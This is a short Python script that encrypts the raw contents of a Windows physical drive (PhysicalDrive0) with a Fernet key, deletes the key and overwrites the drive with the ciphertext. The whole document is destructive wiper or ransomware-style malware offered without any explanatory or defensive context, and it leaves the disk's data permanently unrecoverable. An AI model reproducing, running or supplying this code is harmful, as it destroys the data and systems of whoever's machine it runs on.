from cryptography.fernet import Fernet as fer
key = fer.generate_key()
cipher = fer(key)
with open("\\\\.\\PhysicalDrive0","rb") as f:
    encr_data = cipher.encrypt(f.read())
    del key
with open("\\\\.\\PhysicalDrive0","wb") as f:
    f.write(encr_data)